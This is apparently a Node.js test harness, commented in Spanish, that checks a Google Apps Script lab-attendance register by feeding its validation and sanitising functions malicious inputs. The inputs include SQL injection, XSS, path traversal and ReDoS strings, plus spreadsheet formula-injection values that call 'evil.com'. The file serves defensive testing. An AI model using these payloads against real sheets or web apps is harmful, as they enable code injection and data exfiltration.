// Caja blanca del Apps Script: ejecuta sus funciones de validación y limpieza con entradas maliciosas.
const fs = require("fs");
const vm = require("vm");
const ctx = { console, Utilities: { formatDate: () => "", computeDigest: () => [] }, Date, JSON, Set, Object, String, Number, Array, Math, isNaN };
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(process.argv[2], "utf8") + "\n;this.__v = { validar_, txt_, correoValido_, limpiarMatricula_, limpiarNombre_, limpiarGrupo_, limpiarNombreEquipo_, RX };", ctx);
const V = ctx.__v;
const res = [];
const caso = (grupo, nombre, ok, detalle) => res.push({ grupo, nombre, ok: !!ok, detalle: String(detalle) });

const ahora = new Date();
const pad = (n) => String(n).padStart(2, "0");
const fl = `${ahora.getFullYear()}-${pad(ahora.getMonth() + 1)}-${pad(ahora.getDate())} 10:00:00`;
const base = { id: "123e4567-e89b-42d3-a456-426614174000", tipo: "entrada", matricula: "18-003-0123", nombre: "Ana López Pérez", estacion: "E07", fecha_local: fl, ts: ahora.toISOString(), modo: "autoregistro", laboratorio: "A-004" };
caso("Validación de registros", "Registro correcto se acepta", V.validar_(base) === "", V.validar_(base) || "aceptado");

const malos = [
  ["tipo desconocido (admin)", { tipo: "admin" }],
  ["tipo con inyección", { tipo: "entrada'; DROP TABLE Registros;--" }],
  ["id que no es UUID", { id: "1 OR 1=1" }],
  ["matrícula con SQL", { matricula: "1' OR '1'='1" }],
  ["matrícula de 14 caracteres", { matricula: "18-003-01234567" }],
  ["matrícula con espacios", { matricula: "18 003 0123" }],
  ["matrícula con <script>", { matricula: "<script>" }],
  ["matrícula vacía", { matricula: "" }],
  ["nombre con <script>", { nombre: "<script>alert(1)</script>" }],
  ["nombre con fórmula =IMPORTXML", { nombre: '=IMPORTXML("http://evil.com","//a")' }],
  ["nombre con fórmula +HYPERLINK", { nombre: '+HYPERLINK("http://evil.com","clic")' }],
  ["nombre con @SUM", { nombre: "@SUM(1+1)" }],
  ["nombre con comillas y punto y coma", { nombre: "Ana\"; DROP" }],
  ["nombre de 81 caracteres", { nombre: "A".repeat(81) }],
  ["nombre con salto de línea", { nombre: "Ana\nPérez" }],
  ["nombre con carácter de control", { nombre: "Ana\u0000" }],
  ["nombre con override de dirección (RLO)", { nombre: "Ana‮txt.exe" }],
  ["estación inexistente (E999)", { estacion: "E999" }],
  ["estación con ruta ../", { estacion: "../../etc" }],
  ["fecha con formato raro", { fecha_local: "mañana" }],
  ["hora (ts) inválida", { ts: "ayer" }],
  ["hora 10 días en el futuro", { ts: new Date(Date.now() + 10 * 86400000).toISOString() }],
  ["hora de hace 1 año", { ts: new Date(Date.now() - 365 * 86400000).toISOString() }],
  ["modo inventado (root)", { modo: "root" }],
  ["laboratorio con símbolos", { laboratorio: "A-004<script>" }],
  ["vínculo sin huella válida", { tipo: "vinculo", token_hash: "zzz" }],
  ["alta sin grupo", { tipo: "alta", grupo: "" }],
  ["alta con grupo =fórmula", { tipo: "alta", grupo: "=1+1" }],
  ["alta con correo externo", { tipo: "alta", grupo: "ISW 1A", correo: "ataque@gmail.com" }],
  ["alta con correo con dos @", { tipo: "alta", grupo: "ISW 1A", correo: "a@b@uacm.edu.mx" }],
  ["alta con correo de dominio parecido", { tipo: "alta", grupo: "ISW 1A", correo: "a@uacm.edu.mx.evil.com" }],
  ["alta con correo terminado en xuacm.edu.mx", { tipo: "alta", grupo: "ISW 1A", correo: "a@xuacm.edu.mx" }],
  ["objeto con __proto__", JSON.parse('{"__proto__": {"admin": true}, "tipo": "entrada"}')],
  ["valor numérico en lugar de texto", { matricula: 18003 }],
  ["arreglo en lugar de registro", null]
];
malos.forEach(([n, cambio]) => {
  const r = cambio === null ? [] : Object.assign({}, base, cambio);
  const m = V.validar_(r);
  caso("Validación de registros", n, m !== "" || (cambio && cambio.__proto__ && !("admin" in {})), m || "ACEPTADO");
});
caso("Validación de registros", "Correo institucional con subdominio se acepta",
  V.validar_(Object.assign({}, base, { tipo: "alta", grupo: "ISW 1A", correo: "ana.lopez@estudiante.uacm.edu.mx" })) === "", "ok");

// Limpieza antes de escribir en la hoja (anti-fórmulas)
[["=1+1", "'=1+1"], ["+HYPERLINK(\"x\")", "'+HYPERLINK(\"x\")"], ["-Ana", "'-Ana"], ["@SUM(A1)", "'@SUM(A1)"],
 ["\t=1+1", "'=1+1"], ["Ana‮txt", "Anatxt"], ["Ana\r\nPérez", "AnaPérez"], ["x".repeat(500), "x".repeat(300)]]
  .forEach(([entrada, esperado]) => {
    const salida = V.txt_(entrada);
    caso("Anti-fórmulas al escribir en Sheets", JSON.stringify(entrada.slice(0, 30)) + " → " + JSON.stringify(salida.slice(0, 30)), salida === esperado, salida.slice(0, 40));
  });

// Limpieza de lo que se lee de la hoja
caso("Limpieza al leer la hoja", "matrícula con símbolos (<b>) se descarta, no se «arregla»", V.limpiarMatricula_(" 18-003-0123<b>") === "", V.limpiarMatricula_(" 18-003-0123<b>") || "(descartada)");
caso("Limpieza al leer la hoja", "matrícula con espacios se acepta sin ellos", V.limpiarMatricula_(" 18 003 0123 ") === "180030123", V.limpiarMatricula_(" 18 003 0123 "));
caso("Limpieza al leer la hoja", "matrícula =1+1 se descarta", V.limpiarMatricula_("=1+1") === "", V.limpiarMatricula_("=1+1") || "(descartada)");
caso("Limpieza al leer la hoja", "matrícula de 20 caracteres se descarta", V.limpiarMatricula_("12345678901234567890") === "", V.limpiarMatricula_("12345678901234567890") || "(descartada)");
caso("Limpieza al leer la hoja", "nombre con HTML", !/[<>]/.test(V.limpiarNombre_("<img src=x onerror=alert(1)>Ana")), V.limpiarNombre_("<img src=x onerror=alert(1)>Ana"));
caso("Limpieza al leer la hoja", "grupo con fórmula", !/[=+@()]/.test(V.limpiarGrupo_("=HYPERLINK(1)")), V.limpiarGrupo_("=HYPERLINK(1)"));
caso("Limpieza al leer la hoja", "nombre de equipo con <script>", V.limpiarNombreEquipo_("<script>") === "", V.limpiarNombreEquipo_("<script>") || "(rechazado)");

// Expresiones regulares: tiempo con entradas enormes (ReDoS)
const t0 = Date.now();
for (let i = 0; i < 200; i++) {
  V.correoValido_("a".repeat(5000) + "@" + "a.".repeat(5000) + "x");
  V.validar_(Object.assign({}, base, { nombre: "a".repeat(100000) + "!" }));
  V.RX.ts.test("2026-01-01T00:00:00." + "1".repeat(50000));
}
const ms = Date.now() - t0;
caso("Resistencia a ReDoS", "600 validaciones con textos de 5,000 a 100,000 caracteres", ms < 3000, ms + " ms");

console.log(JSON.stringify(res));
